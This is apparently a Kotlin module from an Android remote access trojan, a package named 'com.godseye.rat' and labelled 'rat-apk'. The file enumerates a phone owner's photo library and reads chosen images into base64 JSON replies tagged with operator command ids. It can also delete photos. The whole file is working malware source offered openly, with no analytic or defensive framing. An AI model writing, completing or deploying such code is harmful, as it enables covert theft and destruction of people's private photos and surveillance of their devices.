// language: Kotlin, file: MediaIndex.kt, target: Android (rat-apk)
package com.godseye.rat

import android.content.ContentUris
import android.content.Context
import android.provider.MediaStore
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject

object MediaIndex {

    fun listPhotos(ctx: Context, id: String, limit: Int): String {
        return try {
            val arr = JSONArray()
            val proj = arrayOf(
                MediaStore.Images.Media._ID,
                MediaStore.Images.Media.DISPLAY_NAME,
                MediaStore.Images.Media.DATE_ADDED,
                MediaStore.Images.Media.SIZE
            )
            val cursor = ctx.contentResolver.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                proj, null, null,
                "${MediaStore.Images.Media.DATE_ADDED} DESC"
            )
            cursor?.use { c ->
                var count = 0
                while (c.moveToNext() && count < limit) {
                    arr.put(JSONObject()
                        .put("id", c.getLong(0))
                        .put("name", c.getString(1) ?: "")
                        .put("date", c.getLong(2))
                        .put("size", c.getLong(3)))
                    count++
                }
            }
            JSONObject().put("type", "photos").put("id", id).put("photos", arr).toString()
        } catch (t: Throwable) {
            JSONObject().put("type", "error").put("id", id)
                .put("error", t.message ?: "photos_fail").toString()
        }
    }

    fun getPhoto(ctx: Context, id: String, photoId: Long): String {
        return try {
            val uri = ContentUris.withAppendedId(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI, photoId
            )
            val bytes = ctx.contentResolver.openInputStream(uri)?.use { it.readBytes() }
            if (bytes != null) {
                JSONObject().put("type", "get_photo").put("id", id)
                    .put("photo_id", photoId)
                    .put("b64", Base64.encodeToString(bytes, Base64.NO_WRAP))
                    .toString()
            } else {
                JSONObject().put("type", "error").put("id", id)
                    .put("error", "photo_not_found").toString()
            }
        } catch (t: Throwable) {
            JSONObject().put("type", "error").put("id", id)
                .put("error", t.message ?: "get_photo_fail").toString()
        }
    }

    fun deletePhoto(ctx: Context, photoId: Long): Boolean {
        return try {
            val uri = ContentUris.withAppendedId(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI, photoId
            )
            ctx.contentResolver.delete(uri, null, null) > 0
        } catch (_: Throwable) { false }
    }
}